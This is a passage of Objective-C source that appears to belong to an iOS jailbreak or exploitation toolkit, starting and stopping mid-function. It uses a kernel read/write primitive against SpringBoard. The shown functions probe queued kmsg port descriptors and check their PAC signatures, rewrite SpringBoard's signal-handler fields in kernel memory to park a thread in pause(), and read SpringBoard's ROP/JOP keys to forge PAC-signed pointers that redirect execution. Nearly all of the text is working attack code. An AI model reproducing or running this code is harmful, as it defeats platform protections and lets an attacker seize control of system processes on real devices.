        @"RC DUO TASK_THREAD_RO_CRED_BRIDGE pid=%d source_pid=%d caller_proc=0x%016llx target_proc=0x%016llx source_proc=0x%016llx caller_task=0x%016llx target_task=0x%016llx caller_thread=0x%016llx target_thread=0x%016llx source_thread=0x%016llx caller_thread_ro=0x%016llx target_thread_ro=0x%016llx source_thread_ro=0x%016llx credential_slot=0x%016llx original_cred=0x%016llx source_cred=0x%016llx target_cred=0x%016llx source_identity=%u:%u target_identity=%u:%u task_for_pid=0x%x task_name_for_pid=0x%x port=0x%x credential_restored=%d kernel_writes=%u elapsed_ms=%.3f result=%@",
        targetPID, credentialPID, selfProc, targetProc, credentialProc,
        selfTask, targetTask, currentThread, targetThread, credentialThread,
        currentTRO, targetTRO, credentialTRO, credentialSlotAddress,
        originalCredential, sourceCredential,
        targetCredential, sourceIdentityA, sourceIdentityB,
        targetIdentityA, targetIdentityB, controlKR, nameKR,
        taskPort ? *taskPort : MACH_PORT_NULL, !credentialInstalled,
        credentialInstalled ? 1U : (passed ?
            (controlKR == KERN_SUCCESS ? 2U : 3U) : 0U), elapsedMs,
        passed ? @"PASS" : @"FAIL");
    if (!passed && error) *error = operationError ?: RCError(190,
        @"direct credential task-port acquisition failed");
    return passed && !credentialInstalled;
}

BOOL krw_duo_kmsg_port_bridge_probe(krw_log_block_t logger,
                                     NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(191,
            @"kmsg port bridge probe requires exact Duo KRW");
        return NO;
    }

    pid_t targetPID = RCTargetPIDFromArguments();
    if (targetPID < 0) {
        if (error) *error = RCError(27,
            @"missing or invalid --rc-target-pid argument");
        return NO;
    }

    mach_port_t queue = MACH_PORT_NULL;
    mach_port_t donor = MACH_PORT_NULL;
    BOOL queued = NO;
    BOOL bulkOpen = NO;
    NSError *operationError = nil;
    BOOL passed = NO;
    CFAbsoluteTime started = CFAbsoluteTimeGetCurrent();

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus,
            [NSString stringWithFormat:@"bulk read begin failed: %@",
                krw_last_error()]);
        goto cleanup;
    }
    bulkOpen = YES;

    kern_return_t kr = mach_port_allocate(mach_task_self(),
        MACH_PORT_RIGHT_RECEIVE, &queue);
    if (kr != KERN_SUCCESS) {
        operationError = RCError(192,
            [NSString stringWithFormat:@"queue allocation failed: 0x%x", kr]);
        goto cleanup;
    }
    kr = mach_port_insert_right(mach_task_self(), queue, queue,
                                MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) {
        operationError = RCError(193,
            [NSString stringWithFormat:@"queue send right failed: 0x%x", kr]);
        goto cleanup;
    }
    kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE,
                            &donor);
    if (kr != KERN_SUCCESS) {
        operationError = RCError(194,
            [NSString stringWithFormat:@"donor allocation failed: 0x%x", kr]);
        goto cleanup;
    }
    kr = mach_port_insert_right(mach_task_self(), donor, donor,
                                MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) {
        operationError = RCError(195,
            [NSString stringWithFormat:@"donor send right failed: 0x%x", kr]);
        goto cleanup;
    }

    RCDuoKmsgPortProbeMessage message = {0};
    message.head.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0) |
        MACH_MSGH_BITS_COMPLEX;
    message.head.msgh_size = sizeof(message);
    message.head.msgh_remote_port = queue;
    message.head.msgh_id = 0x47525659;
    message.body.msgh_descriptor_count = 1;
    message.port.name = donor;
    message.port.disposition = MACH_MSG_TYPE_COPY_SEND;
    message.port.type = MACH_MSG_PORT_DESCRIPTOR;
    message.cookie = UINT64_C(0x4b4d534750524f42);
    kr = mach_msg(&message.head, MACH_SEND_MSG, sizeof(message), 0,
                  MACH_PORT_NULL, MACH_MSG_TIMEOUT_NONE, MACH_PORT_NULL);
    if (kr != KERN_SUCCESS) {
        operationError = RCError(196,
            [NSString stringWithFormat:@"probe message send failed: 0x%x", kr]);
        goto cleanup;
    }
    queued = YES;

    RCLog(logger,
        @"RC DUO KMSG_BRIDGE phase=read-layout queue=0x%x donor=0x%x",
        queue, donor);

    KRWInfo info = krw_info();
    const KRWDuoRemoteCallOffsets *o =
        &kKRWDuoRemoteCallOffsetsCurrent;
    uint64_t selfProc = 0, targetProc = 0;
    uint64_t queueEntry = 0, donorEntry = 0;
    uint64_t rawQueuePort = 0, rawDonorPort = 0;
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError) ||
        !RCResolveProcByPID(targetPID, info.kernelSlide, &targetProc,
                            &operationError)) {
        goto cleanup;
    }
    char targetName[17] = {0};
    if (!RCRead(targetProc + o->proc_name, targetName,
                sizeof(targetName) - 1, &operationError,
                @"kmsg target name") ||
        strcmp(targetName, "SpringBoard") != 0) {
        if (!operationError) operationError = RCError(40,
            @"kmsg bridge target was not SpringBoard");
        goto cleanup;
    }
    uint64_t selfTask = selfProc + o->proc_task;
    uint64_t targetTask = targetProc + o->proc_task;
    if (!RCReadPortEntry(selfTask, queue, &queueEntry, &rawQueuePort,
                         &operationError) ||
        !RCReadPortEntry(selfTask, donor, &donorEntry, &rawDonorPort,
                         &operationError)) {
        goto cleanup;
    }
    uint64_t queuePort = RCPointerForAccess(rawQueuePort);
    uint64_t donorPort = RCPointerForAccess(rawDonorPort);
    uint64_t rawKmsg = 0;
    if (!RCRead64(queuePort + 0x28, &rawKmsg, &operationError,
                  @"ipc_port message head")) {
        goto cleanup;
    }
    uint64_t kmsg = RCPointerForAccess(rawKmsg);
    if (!RCIsKernelPointer(kmsg) || (kmsg & 7)) {
        operationError = RCError(197,
            [NSString stringWithFormat:
                @"invalid queued kmsg pointer 0x%016llx", rawKmsg]);
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO KMSG_BRIDGE phase=descriptor-read raw_kmsg=0x%016llx kmsg=0x%016llx slot=0x%016llx",
        rawKmsg, kmsg, kmsg + 0x64);
    uint64_t descriptorRaw = 0;
    if (!RCRead64(kmsg + 0x64, &descriptorRaw, &operationError,
                  @"queued kmsg port descriptor")) {
        goto cleanup;
    }
    unsigned descriptorMatches =
        RCPointerForAccess(descriptorRaw) == donorPort ? 1 : 0;
    size_t descriptorOffset = 0x64;

    uint64_t rawTargetControl = 0;
    uint64_t targetControlWord = 0;
    uint64_t rawTargetKobject = 0;
    if (!RCRead64(targetTask + 0xc0, &rawTargetControl, &operationError,
                  @"target cached control port") ||
        !RCIsKernelPointer(RCPointerForAccess(rawTargetControl))) {
        if (!operationError) operationError = RCError(198,
            @"target cached control port was absent");
        goto cleanup;
    }
    uint64_t targetControl = RCPointerForAccess(rawTargetControl);
    if (!RCRead64(targetControl, &targetControlWord, &operationError,
                  @"target control port word") ||
        !RCRead64(targetControl + o->ipc_port_kobject,
                  &rawTargetKobject, &operationError,
                  @"target control port kobject")) {
        goto cleanup;
    }
    uint64_t targetKobject = RCPointerForAccess(rawTargetKobject);
    uint64_t descriptorSlot = kmsg + 0x64;
    uint64_t descriptorModifier =
        (descriptorSlot & UINT64_C(0x0000ffffffffffff)) |
        UINT64_C(0x01ab000000000000);
    uint64_t strippedDescriptor = RCLocalXPACD(descriptorRaw);
    uint64_t signedDonor = RCLocalPACDA(donorPort, descriptorModifier);
    uint64_t signedStripped = RCLocalPACDA(strippedDescriptor,
                                           descriptorModifier);
    BOOL localPACMatches = signedDonor == descriptorRaw ||
        signedStripped == descriptorRaw;
    passed = descriptorMatches == 1 && localPACMatches &&
        (uint8_t)targetControlWord == 17 && targetKobject == targetTask;
    RCLog(logger,
        @"RC DUO KMSG_BRIDGE layout queue_entry=0x%016llx queue_port=0x%016llx kmsg=0x%016llx donor_entry=0x%016llx donor_port=0x%016llx descriptor_matches=%u descriptor_offset=0x%zx descriptor_raw=0x%016llx descriptor_modifier=0x%016llx descriptor_xpacd=0x%016llx signed_donor=0x%016llx signed_xpacd=0x%016llx local_pac_match=%d target_task=0x%016llx target_control=0x%016llx target_type=%u target_kobject=0x%016llx kernel_writes=0 elapsed_ms=%.3f result=%@",
        queueEntry, queuePort, kmsg, donorEntry, donorPort,
        descriptorMatches, descriptorOffset, descriptorRaw,
        descriptorModifier, strippedDescriptor, signedDonor,
        signedStripped, localPACMatches, targetTask, targetControl,
        (unsigned)(uint8_t)targetControlWord, targetKobject,
        (CFAbsoluteTimeGetCurrent() - started) * 1000.0,
        passed ? @"PASS" : @"FAIL");
    if (!passed) operationError = RCError(199,
        @"kmsg descriptor signature did not match local PACDA or target control port validation failed");

cleanup:
    if (bulkOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK && !operationError) {
            operationError = RCError(endStatus,
                @"kmsg bridge bulk read cleanup failed");
            passed = NO;
        }
    }
    if (queued && MACH_PORT_VALID(queue)) {
        RCDuoKmsgPortProbeMessage received = {0};
        mach_msg(&received.head, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0,
                 sizeof(received), queue, 1000, MACH_PORT_NULL);
    }
    if (MACH_PORT_VALID(donor))
        mach_port_destroy(mach_task_self(), donor);
    if (MACH_PORT_VALID(queue))
        mach_port_destroy(mach_task_self(), queue);
    if (!passed && error) *error = operationError ?: RCError(199,
        @"kmsg port bridge read-only probe failed");
    return passed;
}

BOOL krw_duo_signal_direct_pause_probe(krw_log_block_t logger,
                                        NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(167,
            @"direct signal pause requires exact Duo KRW");
        return NO;
    }

    enum {
        RCSignalTrampolineOffset = 0x100,
        RCSignalCatchMaskOffset = 0x200,
        RCSignalFieldCount = 5,
    };
    const int parkSignal = SIGUSR2;
    const uint32_t parkBit = UINT32_C(1) << (parkSignal - 1);
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    BOOL sessionOpen = NO, deliveryIssued = NO, retained = NO;
    unsigned parkedCount = 0;
    uint64_t targetProc = 0;
    uint64_t fieldAddress[RCSignalFieldCount] = {0};
    uint64_t originalField[RCSignalFieldCount] = {0};
    uint64_t armedField[RCSignalFieldCount] = {0};
    unsigned writtenFields = 0;

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus,
            @"direct signal pause bulk session failed");
        goto cleanup;
    }
    sessionOpen = YES;
    pid_t targetPID = RCTargetPIDFromArguments();
    if (targetPID < 0) {
        operationError = RCError(27,
            @"missing or invalid --rc-target-pid argument");
        goto cleanup;
    }
    if (!RCResolveProcByPID(targetPID, info.kernelSlide, &targetProc,
                            &operationError)) goto cleanup;
    char targetName[17] = {0};
    if (!RCRead(targetProc + o->proc_name, targetName,
                sizeof(targetName) - 1, &operationError,
                @"direct signal pause target name") ||
        strcmp(targetName, "SpringBoard") != 0) {
        if (!operationError) operationError = RCError(40,
            @"direct signal pause target was not SpringBoard");
        goto cleanup;
    }

    void *pauseSymbol = dlsym(RTLD_DEFAULT, "pause");
    intptr_t pauseSlide = 0;
    uint32_t targetSlide = 0;
    uint64_t pausePC = (uint64_t)(uintptr_t)pauseSymbol & kDuoUserVAMask;
    uint64_t targetTask = targetProc + o->proc_task;
    if (!pausePC || !RCDyldSlideForAddress(pauseSymbol, &pauseSlide) ||
        pauseSlide < 0 || (uint64_t)pauseSlide > UINT32_MAX ||
        !RCRead32(targetTask + o->task_shared_region_slide, &targetSlide,
                  &operationError, @"direct signal pause target slide")) {
        if (!operationError) operationError = RCError(168,
            @"direct signal pause address resolution failed");
        goto cleanup;
    }
    uint64_t targetPausePC = pausePC - (uint64_t)pauseSlide + targetSlide;
    if (!targetPausePC || targetPausePC > kDuoUserVAMask) {
        operationError = RCError(168,
            @"direct signal pause translated address was invalid");
        goto cleanup;
    }

    uint64_t targetSigacts = targetProc + o->proc_sigacts;
    fieldAddress[0] = targetSigacts + parkSignal * sizeof(uint64_t);
    fieldAddress[1] = targetSigacts + RCSignalTrampolineOffset +
        parkSignal * sizeof(uint64_t);
    fieldAddress[2] = targetSigacts + RCSignalCatchMaskOffset +
        (parkSignal & ~1) * sizeof(uint32_t);
    fieldAddress[3] = targetProc + (o->proc_sigmask & ~7U);
    fieldAddress[4] = targetProc + (o->proc_sigcatch & ~7U);
    for (unsigned index = 0; index < RCSignalFieldCount; ++index) {
        if (!RCRead64(fieldAddress[index], &originalField[index],
                      &operationError, [NSString stringWithFormat:
                          @"direct signal pause field %u", index])) {
            goto cleanup;
        }
    }
    if (originalField[0] || originalField[1] ||
        ((uint32_t)originalField[4] & parkBit) != 0) {
        operationError = RCError(169,
            @"SpringBoard SIGUSR2 action was already occupied");
        goto cleanup;
    }
    /* The handler value only keeps the disposition in the caught state.
     * The kernel enters ps_trampact directly, so this path performs no
     * authenticated indirect branch at all. */
    armedField[0] = targetPausePC;
    armedField[1] = targetPausePC;
    armedField[2] = originalField[2];
    if (parkSignal & 1)
        armedField[2] &= UINT64_C(0x00000000ffffffff);
    else
        armedField[2] &= UINT64_C(0xffffffff00000000);
    armedField[3] = originalField[3] &
        ~((uint64_t)parkBit << 32);
    armedField[4] = originalField[4] | parkBit;
    for (unsigned index = 0; index < RCSignalFieldCount; ++index) {
        if (!RCWriteSavedStateWord(fieldAddress[index], armedField[index],
                                   &operationError,
                                   [NSString stringWithFormat:
                                       @"direct signal pause arm field %u",
                                       index])) goto cleanup;
        writtenFields = index + 1;
    }
    RCLog(logger,
        @"RC DUO SIGNAL_DIRECT armed=1 pid=%d signal=%d trampoline=0x%016llx pac_required=0 post_delivery_access=0 host_window_s=12",
        targetPID, parkSignal, targetPausePC);
    /* The app sandbox cannot signal SpringBoard.  Once armed, relinquish the
     * target addresses and let the paired host send SIGUSR2 in this window. */
    deliveryIssued = YES;
    retained = YES;
    writtenFields = 0;
    sleep(12);
    uint64_t liveProc = 0;
    if (!RCResolveProcByPID(targetPID, info.kernelSlide, &liveProc,
                            &operationError) || liveProc != targetProc) {
        if (!operationError) operationError = RCError(171,
            @"SpringBoard identity changed during direct pause window");
        goto cleanup;
    }
    uint64_t listHead = targetTask + o->task_threads;
    uint64_t currentThread = 0;
    if (!RCReadPointer(listHead, &currentThread, &operationError,
                       @"direct signal pause first thread")) goto cleanup;
    for (unsigned traversed = 0; traversed < 64; ++traversed) {
        uint64_t savedState = 0, nextThread = 0;
        RCDuoSavedStateHead head = {0};
        RCDuoSavedStateTail tail = {0};
        if (RCReadSavedStateSparse(currentThread, &savedState, &head, &tail,
                                   NULL, @"direct signal pause state")) {
            uint64_t pc = tail.pc & kDuoUserVAMask;
            uint64_t lr = tail.lr & kDuoUserVAMask;
            RCLog(logger,
                @"RC DUO SIGNAL_DIRECT sample_thread=0x%016llx pc=0x%016llx lr=0x%016llx",
                currentThread, pc, lr);
            if ((pc >= targetPausePC && pc < targetPausePC + 0x200) ||
                (lr >= targetPausePC && lr < targetPausePC + 0x200)) {
                uint64_t registers[6] = {0};
                BOOL registersRead = YES;
                for (unsigned index = 0; index < 6; ++index) {
                    if (!RCRead64(savedState +
                                      offsetof(RCDuoSavedState64, x) +
                                      index * sizeof(uint64_t),
                                  &registers[index], NULL,
                                  @"direct signal pause register")) {
                        registersRead = NO;
                        break;
                    }
                }
                ++parkedCount;
                RCLog(logger,
                    @"RC DUO SIGNAL_DIRECT parked=1 pid=%d thread=0x%016llx state=0x%016llx pc=0x%016llx sp=0x%016llx lr=0x%016llx registers=%d x0=0x%016llx x1=0x%016llx x2=0x%016llx x3=0x%016llx ucontext=0x%016llx token=0x%016llx",
                    targetPID, currentThread, savedState, pc,
                    tail.sp & kDuoUserVAMask, tail.lr & kDuoUserVAMask,
                    registersRead, registers[0], registers[1], registers[2],
                    registers[3], registers[4], registers[5]);
            }
        }
        if (!RCReadPointer(currentThread + o->thread_task_threads,
                           &nextThread, NULL,
                           @"direct signal pause next thread") ||
            nextThread == listHead || nextThread == currentThread) {
            break;
        }
        currentThread = nextThread;
    }
    if (parkedCount != 1) {
        operationError = RCError(172,
            @"direct signal pause did not find exactly one parked thread");
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO SIGNAL_DIRECT result=PARKED pid=%d host_window_complete=1 parked=%u retained=1 restart_required=1",
        targetPID, parkedCount);

cleanup:
    if (writtenFields && !deliveryIssued) {
        for (int index = (int)writtenFields - 1; index >= 0; --index) {
            (void)RCWriteSavedStateWord(fieldAddress[index],
                                        originalField[index], NULL,
                                        @"direct signal pause rollback");
        }
    }
    if (sessionOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK && !operationError) {
            operationError = RCError(endStatus,
                @"direct signal pause bulk cleanup failed");
        }
    }
    BOOL passed = deliveryIssued && retained && parkedCount == 1 &&
        !operationError;
    if (!passed && error) *error = operationError ?: RCError(170,
        @"direct signal pause failed");
    return passed;
}

BOOL krw_duo_signal_direct_pause_inspect(krw_log_block_t logger,
                                          NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(171,
            @"direct signal pause inspection requires exact Duo KRW");
        return NO;
    }
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    BOOL sessionOpen = NO, passed = NO;
    uint64_t targetProc = 0;
    unsigned traversed = 0, parkedCount = 0;

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus,
            @"direct pause inspect bulk session failed");
        goto cleanup;
    }
    sessionOpen = YES;
    pid_t targetPID = RCTargetPIDFromArguments();
    if (targetPID < 0 ||
        !RCResolveProcByPID(targetPID, info.kernelSlide, &targetProc,
                            &operationError)) {
        if (!operationError) operationError = RCError(27,
            @"missing or invalid --rc-target-pid argument");
        goto cleanup;
    }
    char targetName[17] = {0};
    if (!RCRead(targetProc + o->proc_name, targetName,
                sizeof(targetName) - 1, &operationError,
                @"direct pause inspect target name") ||
        strcmp(targetName, "SpringBoard") != 0) {
        if (!operationError) operationError = RCError(40,
            @"direct pause inspect target was not SpringBoard");
        goto cleanup;
    }
    void *pauseSymbol = dlsym(RTLD_DEFAULT, "pause");
    intptr_t pauseSlide = 0;
    uint32_t targetSlide = 0;
    uint64_t localPause =
        (uint64_t)(uintptr_t)pauseSymbol & kDuoUserVAMask;
    uint64_t targetTask = targetProc + o->proc_task;
    if (!localPause || !RCDyldSlideForAddress(pauseSymbol, &pauseSlide) ||
        pauseSlide < 0 || (uint64_t)pauseSlide > UINT32_MAX ||
        !RCRead32(targetTask + o->task_shared_region_slide, &targetSlide,
                  &operationError, @"direct pause inspect target slide")) {
        if (!operationError) operationError = RCError(172,
            @"direct pause inspect address resolution failed");
        goto cleanup;
    }
    uint64_t targetPause = localPause - (uint64_t)pauseSlide + targetSlide;
    uint64_t listHead = targetTask + o->task_threads;
    uint64_t currentThread = 0;
    if (!RCReadPointer(listHead, &currentThread, &operationError,
                       @"direct pause inspect first thread")) goto cleanup;
    for (; traversed < 64; ++traversed) {
        uint64_t savedState = 0, nextThread = 0;
        RCDuoSavedStateHead head = {0};
        RCDuoSavedStateTail tail = {0};
        if (RCReadSavedStateSparse(currentThread, &savedState, &head, &tail,
                                   NULL, @"direct pause inspect state")) {
            uint64_t pc = tail.pc & kDuoUserVAMask;
            uint64_t lr = tail.lr & kDuoUserVAMask;
            RCLog(logger,
                @"RC DUO SIGNAL_DIRECT inspect_thread=0x%016llx pc=0x%016llx lr=0x%016llx",
                currentThread, pc, lr);
            if ((pc >= targetPause && pc < targetPause + 0x200) ||
                (lr >= targetPause && lr < targetPause + 0x200)) {
                uint64_t registers[6] = {0};
                BOOL registersRead = YES;
                for (unsigned index = 0; index < 6; ++index) {
                    if (!RCRead64(savedState +
                                      offsetof(RCDuoSavedState64, x) +
                                      index * sizeof(uint64_t),
                                  &registers[index], NULL,
                                  @"direct pause inspect register")) {
                        registersRead = NO;
                        break;
                    }
                }
                ++parkedCount;
                RCLog(logger,
                    @"RC DUO SIGNAL_DIRECT parked=1 pid=%d thread=0x%016llx state=0x%016llx pc=0x%016llx sp=0x%016llx lr=0x%016llx registers=%d x0=0x%016llx x1=0x%016llx x2=0x%016llx x3=0x%016llx ucontext=0x%016llx token=0x%016llx",
                    targetPID, currentThread, savedState, pc,
                    tail.sp & kDuoUserVAMask, tail.lr & kDuoUserVAMask,
                    registersRead, registers[0], registers[1], registers[2],
                    registers[3], registers[4], registers[5]);
            }
        }
        if (!RCReadPointer(currentThread + o->thread_task_threads,
                           &nextThread, NULL,
                           @"direct pause inspect next thread") ||
            nextThread == listHead) {
            ++traversed;
            break;
        }
        if (nextThread == currentThread) break;
        currentThread = nextThread;
    }
    passed = parkedCount == 1;
    RCLog(logger,
        @"RC DUO SIGNAL_DIRECT inspect=%@ pid=%d threads=%u parked=%u pause=0x%016llx writes=0",
        passed ? @"PASS" : @"FAIL", targetPID, traversed, parkedCount,
        targetPause);
    if (!passed) operationError = RCError(173,
        @"direct pause inspection did not find exactly one parked thread");

cleanup:
    if (sessionOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK) {
            passed = NO;
            if (!operationError) operationError = RCError(endStatus,
                @"direct pause inspect bulk cleanup failed");
        }
    }
    if (!passed && error) *error = operationError ?: RCError(174,
        @"direct pause inspection failed");
    return passed;
}

static BOOL RCVerifySpringBoardKernelIdentity(
    pid_t pid, uint64_t slide, uint64_t expectedProc,
    NSError **error, NSString *label) {
    uint64_t liveProc = 0;
    char name[17] = {0};
    if (!RCResolveProcByPID(pid, slide, &liveProc, error) ||
        liveProc != expectedProc ||
        !RCRead(liveProc + kKRWDuoRemoteCallOffsetsCurrent.proc_name,
                name, sizeof(name) - 1, error,
                [label stringByAppendingString:@" proc name"]) ||
        strcmp(name, "SpringBoard") != 0) {
        if (error && !*error) *error = RCError(210,
            [NSString stringWithFormat:
                @"%@ identity mismatch expected=0x%016llx live=0x%016llx name=%s",
                label, expectedProc, liveProc, name]);
        return NO;
    }
    return YES;
}

static __attribute__((unused)) BOOL
RCRetiredSignalSavedStateJOPGetpidProbe(krw_log_block_t logger,
                                        NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(209,
            @"saved-state signal call requires exact Duo KRW");
        return NO;
    }

    enum {
        RCSignalTrampolineOffset = 0x100,
        RCSignalCatchMaskOffset = 0x200,
        RCSignalFieldCount = 8,
        RCHostWindowSeconds = 8,
    };
    const int kickSignal = SIGALRM;
    const int parkSignal = SIGUSR2;
    const uint32_t kickBit = UINT32_C(1) << (kickSignal - 1);
    const uint32_t parkBit = UINT32_C(1) << (parkSignal - 1);
    const uint32_t signalBits = kickBit | parkBit;
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    RCDuoPACSigner actionSigner, stateSigner;
    RCInitializePACSigner(&actionSigner);
    RCInitializePACSigner(&stateSigner);
    struct sigaction oldLocalAction = {0};
    BOOL localActionInstalled = NO, sessionOpen = NO;
    BOOL parkDeliveryMayHaveOccurred = NO;
    BOOL targetParked = NO, released = NO, passed = NO;
    uint64_t selfProc = 0, selfTask = 0;
    uint64_t targetProc = 0, targetTask = 0, firstThread = 0;
    uint64_t parkedThread = 0, parkedState = 0;
    uint64_t targetRopKey = 0, targetJopKey = 0;
    uint64_t targetPause = 0, targetGetpid = 0, targetTrampoline = 0;
    uint64_t signedPause = 0, signedGetpid = 0;
    uint64_t originalX16 = 0, originalX17 = 0, originalJOPHash = 0;
    uint64_t fieldAddress[RCSignalFieldCount] = {0};
    uint64_t originalField[RCSignalFieldCount] = {0};
    uint64_t armedField[RCSignalFieldCount] = {0};
    unsigned writtenFields = 0, parkedCount = 0;
    RCDuoSavedStateHead parkedHead = {0};
    RCDuoSavedStateTail parkedTail = {0};
    CFAbsoluteTime started = CFAbsoluteTimeGetCurrent();

    pid_t targetPID = RCTargetPIDFromArguments();
    if (targetPID < 0) {
        operationError = RCError(210,
            @"missing or invalid --rc-target-pid argument");
        goto cleanup;
    }

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus,
            @"saved-state signal bulk session failed");
        goto cleanup;
    }
    sessionOpen = YES;
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError) ||
        !RCResolveProcByPID(targetPID, info.kernelSlide, &targetProc,
                            &operationError)) goto cleanup;
    selfTask = selfProc + o->proc_task;
    targetTask = targetProc + o->proc_task;
    char targetName[17] = {0};
    if (!RCRead(targetProc + o->proc_name, targetName,
                sizeof(targetName) - 1, &operationError,
                @"saved-state target name") ||
        strcmp(targetName, "SpringBoard") != 0 ||
        !RCReadPointer(targetTask + o->task_threads, &firstThread,
                       &operationError, @"saved-state first thread") ||
        !RCRead64(firstThread + o->thread_rop_pid, &targetRopKey,
                  &operationError, @"saved-state target ROP key") ||
        !RCRead64(firstThread + o->thread_jop_pid, &targetJopKey,
                  &operationError, @"saved-state target JOP key") ||
        (targetRopKey | targetJopKey) == 0) {
        if (!operationError) operationError = RCError(211,
            @"saved-state target validation failed");
        goto cleanup;
    }

    struct sigaction localAction = {0};
    localAction.sa_handler = RCDuoSignalProbeHandler;
    sigemptyset(&localAction.sa_mask);
    if (sigaction(kickSignal, &localAction, &oldLocalAction) != 0) {
        operationError = RCError(errno, [NSString stringWithFormat:
            @"local SIGALRM probe failed: %s", strerror(errno)]);
        goto cleanup;
    }
    localActionInstalled = YES;
    uint64_t localTrampolineRaw = 0;
    if (!RCRead64(selfProc + o->proc_sigacts +
                      RCSignalTrampolineOffset +
                      kickSignal * sizeof(uint64_t),
                  &localTrampolineRaw, &operationError,
                  @"saved-state local signal trampoline")) goto cleanup;
    if (sigaction(kickSignal, &oldLocalAction, NULL) != 0) {
        operationError = RCError(errno,
            @"local SIGALRM probe restore failed");
        goto cleanup;
    }
    localActionInstalled = NO;

    void *pauseSymbol = dlsym(RTLD_DEFAULT, "pause");
    void *getpidSymbol = dlsym(RTLD_DEFAULT, "getpid");
    uint64_t localPause = (uint64_t)(uintptr_t)pauseSymbol & kDuoUserVAMask;
    uint64_t localGetpid = (uint64_t)(uintptr_t)getpidSymbol & kDuoUserVAMask;
    uint64_t localTrampoline = localTrampolineRaw & kDuoUserVAMask;
    intptr_t pauseSlide = 0, getpidSlide = 0, trampolineSlide = 0;
    uint32_t targetSlide = 0;
    if (!localPause || !localGetpid || !localTrampoline ||
        !RCDyldSlideForAddress(pauseSymbol, &pauseSlide) ||
        !RCDyldSlideForAddress(getpidSymbol, &getpidSlide) ||
        !RCDyldSlideForAddress(
            (const void *)(uintptr_t)localTrampoline, &trampolineSlide) ||
        pauseSlide < 0 || pauseSlide != getpidSlide ||
        pauseSlide != trampolineSlide ||
        (uint64_t)pauseSlide > UINT32_MAX ||
        !RCRead32(targetTask + o->task_shared_region_slide, &targetSlide,
                  &operationError, @"saved-state target shared-cache slide")) {
        if (!operationError) operationError = RCError(212,
            @"saved-state shared-cache translation failed");
        goto cleanup;
    }
    targetPause = localPause - (uint64_t)pauseSlide + targetSlide;
    targetGetpid = localGetpid - (uint64_t)getpidSlide + targetSlide;
    targetTrampoline = localTrampoline - (uint64_t)trampolineSlide +
        targetSlide;
    if (!targetPause || targetPause > kDuoUserVAMask ||
        !targetGetpid || targetGetpid > kDuoUserVAMask ||
        !targetTrampoline || targetTrampoline > kDuoUserVAMask) {
        operationError = RCError(212,
            @"translated signal call addresses were invalid");
        goto cleanup;
    }

    if (!RCPreparePACSigner(selfTask, targetRopKey, targetJopKey,
                            &actionSigner, &operationError) ||
        !RCExecutePACSigner(&actionSigner,
                            targetPause, 0, targetGetpid, 0,
                            &signedPause, &signedGetpid,
                            &operationError)) goto cleanup;
    RCDestroyPACSigner(&actionSigner);
    if (!RCPreparePACSigner(selfTask, targetRopKey, targetJopKey,
                            &stateSigner, &operationError)) goto cleanup;

    uint64_t targetSigacts = targetProc + o->proc_sigacts;
    fieldAddress[0] = targetSigacts + kickSignal * sizeof(uint64_t);
    fieldAddress[1] = targetSigacts + parkSignal * sizeof(uint64_t);
    fieldAddress[2] = targetSigacts + RCSignalTrampolineOffset +
        kickSignal * sizeof(uint64_t);
    fieldAddress[3] = targetSigacts + RCSignalTrampolineOffset +
        parkSignal * sizeof(uint64_t);
    fieldAddress[4] = targetSigacts + RCSignalCatchMaskOffset +
        (kickSignal & ~1) * sizeof(uint32_t);
    fieldAddress[5] = targetSigacts + RCSignalCatchMaskOffset +
        (parkSignal & ~1) * sizeof(uint32_t);
    fieldAddress[6] = targetProc + (o->proc_sigmask & ~7U);
    fieldAddress[7] = targetProc + (o->proc_sigcatch & ~7U);
    for (unsigned index = 0; index < RCSignalFieldCount; ++index) {
        if (!RCRead64(fieldAddress[index], &originalField[index],
                      &operationError, [NSString stringWithFormat:
                          @"saved-state signal field %u", index])) {
            goto cleanup;
        }
    }
    if (originalField[0] || originalField[1] ||
        originalField[2] || originalField[3] ||
        (originalField[6] & ((uint64_t)signalBits << 32)) != 0 ||
        ((uint32_t)originalField[7] & signalBits) != 0) {
        operationError = RCError(213,
            @"SpringBoard SIGALRM/SIGUSR2 state was already occupied");
        goto cleanup;
    }
    armedField[0] = signedGetpid;
    armedField[1] = signedPause;
    armedField[2] = targetTrampoline;
    armedField[3] = targetTrampoline;
    armedField[4] = originalField[4] &
        (kickSignal & 1 ? UINT64_C(0x00000000ffffffff) :
                          UINT64_C(0xffffffff00000000));
    armedField[5] = originalField[5] &
